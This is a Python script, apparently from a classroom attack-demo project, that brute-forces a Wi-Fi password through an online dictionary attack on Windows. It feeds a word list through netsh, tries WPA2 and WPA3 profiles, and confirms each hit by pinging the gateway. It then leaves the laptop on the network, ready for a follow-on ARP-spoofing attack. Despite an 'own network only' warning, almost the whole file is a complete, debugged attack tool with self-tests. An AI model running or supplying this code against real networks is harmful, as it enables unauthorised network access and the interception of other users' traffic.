# wifi_crack.py
# STEP 0 (optional): how Laptop C gets ONTO the Wi-Fi in the first place.
#
# The rest of the project assumes C is already on the same Wi-Fi as A and B.
# This file shows the step BEFORE that: guessing the Wi-Fi password so C can join
# a network it was never given the key to.
#
# THE HONEST TRUTH ABOUT WHAT IS POSSIBLE HERE
#   A "real hacker" cracks Wi-Fi OFFLINE: capture the WPA2 4-way handshake with a
#   special monitor-mode adapter, then try billions of passwords per second with
#   hashcat on a GPU. Normal Windows laptops CANNOT do that - the built-in Wi-Fi
#   driver has no monitor mode or packet injection. So we use the only method that
#   really works on this hardware:
#
#   ONLINE DICTIONARY ATTACK
#     For each password in a word list, actually ask Windows to connect to the
#     network with that password. If Windows reaches the "connected" state, that
#     password was right. If not, try the next one.
#
#   This is slow (a few seconds per guess) and NOISY (the router sees every failed
#   attempt, and many routers temporarily lock you out after a burst). It ONLY
#   finds the password if it is in your list. That is the whole security lesson:
#     - a weak password ("12345678", "password", the family name) IS in every list
#       -> found in seconds.
#     - a long random password is in NO list -> never found. Encryption of the
#       Wi-Fi link holds, exactly like the AES voice does.
#
# USE ON YOUR OWN NETWORK ONLY. This is a classroom demo of why weak Wi-Fi
# passwords are dangerous - run it against the network you own and were told to
# test, nothing else.
#
# Windows only (uses netsh wlan). C must run as Administrator to add profiles.

import subprocess
import tempfile
import os
import time
from xml.sax.saxutils import escape


# ---- netsh helper -----------------------------------------------------------
# Same style as arp_mitm.py: run netsh quietly and hand back the result.
def _netsh(args):
    # Decode netsh output as UTF-8, NOT the locale code page. netsh pipes UTF-8, and
    # the locale decoder mangles non-ASCII SSIDs: "Kimo😎" becomes "KimoðŸ˜Ž". That
    # mojibake then fails to match the real network, so delete/add/connect by name
    # silently do nothing - and every guess "connects" through the untouched real
    # profile, reporting the FIRST password as correct. (ASCII names are unaffected.)
    proc = subprocess.run(
        ["netsh"] + args,
        capture_output=True, check=False,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
    proc.stdout = (proc.stdout or b"").decode("utf-8", "replace")
    proc.stderr = (proc.stderr or b"").decode("utf-8", "replace")
    return proc


# A personal (PSK/SAE) Wi-Fi profile. Windows needs this little XML file to describe
# the network and the password before it will try to connect. {ssid} and {key} are
# filled in (and XML-escaped) for each guess; {auth} selects the security mode.
_PROFILE_XML = """<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
  <name>{ssid}</name>
  <SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig>
  <connectionType>ESS</connectionType>
  <connectionMode>manual</connectionMode>
  <MSM><security>
    <authEncryption>
      <authentication>{auth}</authentication>
      <encryption>AES</encryption>
      <useOneX>false</useOneX>
    </authEncryption>
    <sharedKey>
      <keyType>passPhrase</keyType>
      <protected>false</protected>
      <keyMaterial>{key}</keyMaterial>
    </sharedKey>
  </security></MSM>
</WLANProfile>
"""

# Security modes to try, in order, for EACH password. WPA2PSK joins WPA2 and
# WPA2/WPA3-mixed networks; WPA3SAE joins WPA3-only networks (the default on modern
# phone hotspots), which a WPA2PSK profile silently refuses. Trying both means a
# correct password is found whatever mode the network really uses.
_PROFILE_MODES = ["WPA2PSK", "WPA3SAE"]


def build_profile_xml(ssid, password, auth="WPA2PSK"):
    """Return the WLAN profile XML for this SSID + password (both XML-escaped)."""
    return _PROFILE_XML.format(ssid=escape(ssid), key=escape(password), auth=auth)


def list_networks():
    """Names (SSIDs) of the Wi-Fi networks in range, so the user can pick a target."""
    result = _netsh(["wlan", "show", "networks"])
    names = []
    for line in result.stdout.splitlines():
        # Lines look like:  "SSID 1 : MyNetwork"
        if ":" in line and line.strip().upper().startswith("SSID"):
            name = line.split(":", 1)[1].strip()
            if name and name not in names:
                names.append(name)
    return names


def _iface_field(field):
    """Read one field (e.g. 'SSID' or 'State') from `netsh wlan show interfaces`.

    Matched on the exact English key name, so 'SSID' never catches 'BSSID'.
    Returns '' if the field is not present (e.g. when not connected).
    """
    result = _netsh(["wlan", "show", "interfaces"])
    field = field.upper()
    for line in result.stdout.splitlines():
        if ":" not in line:
            continue
        key, value = line.split(":", 1)
        if key.strip().upper() == field:
            return value.strip()
    return ""


def connected_ssid():
    """The SSID Windows is currently joined to, or '' if not connected.

    We match on the SSID *value* (the network's name), which is the same in every
    Windows language - unlike the word "connected", which is translated.
    """
    return _iface_field("SSID")


def _ssid_match(current, target):
    """Compare two network names forgivingly: surrounding spaces and letter case
    are ignored, so a real connection is never missed just because the name the
    user typed differs slightly from how Windows reports it."""
    return current.strip().casefold() == target.strip().casefold()


def _reachable_gateways():
    """The IPv4 default gateways this laptop can actually PING right now, as a set.

    This is the one signal a wrong Wi-Fi password cannot fake. A wrong WPA2 key
    still *associates* (so Windows shows the SSID) but never finishes the 4-way
    handshake, so it gets no IP and no gateway - nothing to reach. A correct key
    gets a DHCP address and a pingable gateway. We read the gateway from
    `route print -4` (the 0.0.0.0/0 rows are plain numbers, so this works on any
    Windows language) and ping it. A real reply line always contains "TTL=" in
    every Windows locale; "unreachable" replies do not, so they are excluded.
    """
    flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
    try:
        routes = subprocess.run(["route", "print", "-4"], capture_output=True,
                                check=False, creationflags=flags)
        text = (routes.stdout or b"").decode("utf-8", "replace")
    except OSError:
        return set()
    gateways = set()
    for line in text.splitlines():
        cols = line.split()
        # Default route row: destination 0.0.0.0, mask 0.0.0.0, then the gateway.
        if (len(cols) >= 3 and cols[0] == "0.0.0.0" and cols[1] == "0.0.0.0"
                and cols[2].count(".") == 3 and cols[2] != "0.0.0.0"):
            gateways.add(cols[2])
    reachable = set()
    for gw in gateways:
        ping = subprocess.run(["ping", "-n", "1", "-w", "900", gw],
                              capture_output=True, check=False, creationflags=flags)
        if b"TTL=" in (ping.stdout or b""):
            reachable.add(gw)
    return reachable


def _parse_passwords(text):
    """Turn a block of text (one password per line) into a clean, de-duplicated list.

    Blank lines and leading/trailing spaces are dropped; order is kept. WPA2
    passwords must be 8..63 characters, so anything outside that cannot be a valid
    key and is skipped (saves pointless connection attempts).
    """
    seen = set()
    passwords = []
    for line in text.splitlines():
        pw = line.strip()
        if not pw or len(pw) < 8 or len(pw) > 63:
            continue
        if pw in seen:
            continue
        seen.add(pw)
        passwords.append(pw)
    return passwords


def load_wordlist(path):
    """Read a word-list file into a clean password list. UTF-8, ignores bad bytes."""
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return _parse_passwords(f.read())


def _try_password(ssid, password, on_log=lambda *_: None, settle_seconds=18.0,
                  off_seconds=6.0, baseline_gateways=frozenset()):
    """Make ONE real connection attempt. True if Windows actually connects.

    Steps: disconnect, add the profile, ask to connect, then watch the interface
    for up to settle_seconds. A wrong password never reaches "connected". When a
    guess fails we log WHY (profile rejected / final interface state) so a silent
    blocker shows up instead of a misleading "password not found".
    """
    # One temp file for "netsh wlan add profile"; rewritten for each security mode.
    handle, xml_path = tempfile.mkstemp(suffix=".xml")
    os.close(handle)
    try:
        # Start this guess from a DISCONNECTED state. A correct password can take
        # longer than one guess to finish associating; without this, that late
        # connection lands while the NEXT (wrong) guess is polling and gets
        # reported as the winner. Wait until we are really off the SSID first, so
        # any "connected" we see below can only be from the key we test now. Keep
        # nudging it off (Windows may auto-rejoin a remembered network).
        _netsh(["wlan", "disconnect"])
        off_deadline = time.time() + off_seconds
        while _ssid_match(connected_ssid(), ssid) and time.time() < off_deadline:
            _netsh(["wlan", "disconnect"])
            time.sleep(0.4)
        # If we are STILL on this SSID, the connection is PRE-EXISTING - a profile
        # Windows keeps auto-rejoining (e.g. C is already on its own hotspot), NOT
        # something our guess achieved. Reading "connected" below would then be that
        # old session: a false positive that reports the FIRST guess as the password.
        # Refuse to guess until the network is truly forgotten.
        if _ssid_match(connected_ssid(), ssid):
            on_log("    ! still connected to \"" + ssid + "\" from before and cannot drop it "
                   "- Windows is auto-rejoining a saved network, so a guess cannot be tested "
                   "honestly (it would look 'found' instantly). Forget this network in Wi-Fi "
                   "settings, then retry.")
            return False

        # Try this password under each security mode (WPA2-PSK, then WPA3-SAE). A phone
        # hotspot is often WPA3-only, which a WPA2 profile silently refuses - so ONE
        # mode failing does NOT mean the password is wrong; we try the next before
        # giving up on this password.
        for auth in _PROFILE_MODES:
            with open(xml_path, "w", encoding="utf-8") as f:
                f.write(build_profile_xml(ssid, password, auth))
            _netsh(["wlan", "disconnect"])
            added = _netsh(["wlan", "add", "profile", "filename=" + xml_path, "user=current"])
            if added.returncode != 0:
                # This mode's profile was rejected (e.g. Windows too old for WPA3, or
                # WLAN AutoConfig off). Show why and try the next mode. returncode, not
                # an English word, so this is correct on non-English Windows too.
                on_log("    ! " + auth + " profile rejected: "
                       + (added.stdout.strip() or added.stderr.strip() or "unknown error"))
                continue
            _netsh(["wlan", "connect", "name=" + ssid, "ssid=" + ssid])

            # Confirm success by REACHABILITY, not by the SSID field. A wrong key
            # still associates, so Windows shows the target SSID all through its failing
            # "authenticating" retries (often well past any hold window) - that is why
            # trusting the SSID reported the FIRST guess as correct. But a wrong key never
            # gets an IP, so it can reach NO gateway. We require: joined to this SSID AND
            # a default gateway is pingable that was NOT already reachable before the guess
            # (baseline_gateways, e.g. a wired link on this laptop). A wrong key cannot
            # produce that; a correct key does within a few seconds.
            deadline = time.time() + settle_seconds
            while time.time() < deadline:
                if _ssid_match(connected_ssid(), ssid) and (_reachable_gateways() - baseline_gateways):
                    return True              # real IP + reachable gateway = key worked
                time.sleep(1.0)

        # Every mode timed out. Report the interface state so the real cause is visible:
        #   disconnected            -> wrong password (expected for most guesses)
        #   authenticating/associating -> RIGHT password but slower than the wait
        #                                 (raise settle_seconds)
        #   connected to a DIFFERENT name -> adapter is busy on another network
        state = _iface_field("State") or "unknown"
        other = connected_ssid()
        detail = state + ((" to \"" + other + "\"") if other and not _ssid_match(other, ssid) else "")
        on_log("    (after try, adapter is: " + detail + ")")
        return False
    finally:
        try:
            os.remove(xml_path)
        except OSError:
            pass


def crack(ssid, passwords, on_log=print, should_stop=lambda: False):
    """Try every password in order. Returns the one that works, or None.

    on_log(text)        - progress, one line per guess (for the GUI feed)
    should_stop()       - return True to abort early (the GUI's Stop button)

    On success we LEAVE C connected to the network (that is the point - C is now
    on the Wi-Fi and can go on to the ARP-spoof attack).
    """
    if not passwords:
        on_log("No usable passwords in the list (WPA2 keys must be 8-63 characters).")
        return None

    # Start from a clean slate: drop any connection and any SAVED profile for this
    # SSID, otherwise a password Windows already remembers would look like a
    # "crack" that our guessing did not actually achieve.
    _netsh(["wlan", "disconnect"])
    _netsh(["wlan", "delete", "profile", "name=" + ssid])

    # Which gateways are reachable while we are OFF the target (e.g. this laptop is
    # also on Ethernet)? Those are not proof of anything. A guess counts as cracked
    # only if it reaches a gateway BEYOND this baseline - see _try_password.
    baseline_gateways = _reachable_gateways()

    # Reality check: visibility. Windows can only ASSOCIATE to a network it is
    # currently seeing in a scan - no password works on a network it cannot see.
    # The scan cache can be stale right after a hotspot starts, so give it a few
    # seconds to appear before deciding it is missing.
    visible = []
    deadline = time.time() + 8.0
    while time.time() < deadline:
        visible = list_networks()
        if any(_ssid_match(name, ssid) for name in visible):
            break
        time.sleep(1.5)
    else:
        on_log("WARNING: \"" + ssid + "\" is NOT visible to this laptop right now.")
        on_log("  Seen instead: " + (", ".join(visible) if visible else "(no networks)"))
        on_log("  Windows cannot join a network it cannot see, so every guess will")
        on_log("  fail. Fix visibility first: move closer, set the hotspot to 2.4 GHz,")
        on_log("  make sure its name is broadcast (not hidden), then scan and retry.")
        on_log("  Trying anyway in case the scan list is just stale ...")

    on_log("Starting online dictionary attack on Wi-Fi \"" + ssid + "\"  ("
           + str(len(passwords)) + " passwords to try).")
    on_log("This is slow - a few seconds each - and the router sees every attempt.")

    for index, password in enumerate(passwords, start=1):
        if should_stop():
            on_log("Stopped by user after " + str(index - 1) + " attempts.")
            return None
        on_log("  [" + str(index) + "/" + str(len(passwords)) + "] trying: " + password)
        if _try_password(ssid, password, on_log, baseline_gateways=baseline_gateways):
            on_log("PASSWORD FOUND: \"" + ssid + "\" = " + password)
            on_log("C is now connected to the network - ready for the real attack.")
            return password

    on_log("Word list exhausted - password not found. (A strong password is in no "
           "list; that is exactly why it is safe.)")
    return None


# ---- tiny self-check (no Wi-Fi hardware needed) ----------------------------
# Runs the pure logic - XML building and word-list cleaning - so a typo here is
# caught without having to stand next to a router.  Run:  python wifi_crack.py
if __name__ == "__main__":
    # XML escaping: a password with an ampersand must not break the XML.
    xml = build_profile_xml("My&Net", "pa<ss>&word")
    assert "<name>My&amp;Net</name>" in xml, "SSID not escaped"
    assert "pa&lt;ss&gt;&amp;word" in xml, "password not escaped"
    assert "<authentication>WPA2PSK</authentication>" in xml, "default mode should be WPA2PSK"
    # WPA3 mode must render too (phone hotspots are often WPA3-only).
    assert "<authentication>WPA3SAE</authentication>" in build_profile_xml("N", "12345678", "WPA3SAE")

    # Word-list cleaning: trims spaces, drops blanks, de-duplicates, and enforces
    # the WPA2 8..63 length rule.
    cleaned = _parse_passwords(
        "  12345678 \n\nshort\n12345678\nthisisalongenoughpassword\n" + ("x" * 64) + "\n")
    assert cleaned == ["12345678", "thisisalongenoughpassword"], cleaned

    # Guard: a pre-existing connection we cannot drop must NOT be read as a "crack".
    # Simulate Windows stuck-connected to the target (the exact bug: first guess
    # reported as found in ~1s). _try_password must return False, not a false positive.
    _saved_netsh, _saved_connected, _saved_gw = _netsh, connected_ssid, _reachable_gateways
    _netsh = lambda args: subprocess.CompletedProcess(args, 0, "", "")
    connected_ssid = lambda: "StuckNet"
    _reachable_gateways = lambda: set()
    try:
        assert _try_password("StuckNet", "123456789",
                             on_log=lambda *_: None, off_seconds=0.5) is False, \
            "stale pre-existing connection was falsely reported as the password"
    finally:
        _netsh, connected_ssid, _reachable_gateways = _saved_netsh, _saved_connected, _saved_gw

    # The real bug: a WRONG key keeps the SSID shown (it associates) but gets no IP,
    # so no gateway is reachable. Even with the SSID present the WHOLE time, that must
    # NOT count as found. This is the case the old SSID-only check failed on.
    _saved_netsh, _saved_connected, _saved_gw = _netsh, connected_ssid, _reachable_gateways
    _netsh = lambda args: subprocess.CompletedProcess(args, 0, "", "")
    connected_ssid = lambda: "Net"              # SSID shown the entire attempt...
    _reachable_gateways = lambda: set()         # ...but nothing reachable (no IP)
    try:
        assert _try_password("Net", "wrongpass1", on_log=lambda *_: None,
                             settle_seconds=3.0, off_seconds=0.3) is False, \
            "a wrong key that keeps the SSID shown was wrongly reported as the password"
    finally:
        _netsh, connected_ssid, _reachable_gateways = _saved_netsh, _saved_connected, _saved_gw

    # Sustained: a CORRECT key joins the SSID AND reaches a NEW gateway -> found.
    _saved_netsh, _saved_connected, _saved_gw = _netsh, connected_ssid, _reachable_gateways
    _netsh = lambda args: subprocess.CompletedProcess(args, 0, "", "")
    _t1 = time.time()
    connected_ssid = lambda: "" if (time.time() - _t1) < 0.5 else "Net"
    _reachable_gateways = lambda: (set() if (time.time() - _t1) < 0.5 else {"192.168.1.1"})
    try:
        assert _try_password("Net", "correctpass", on_log=lambda *_: None,
                             settle_seconds=4.0, off_seconds=0.3) is True, \
            "a real connection with a reachable gateway was not reported as the password"
    finally:
        _netsh, connected_ssid, _reachable_gateways = _saved_netsh, _saved_connected, _saved_gw

    print("wifi_crack self-check passed.")
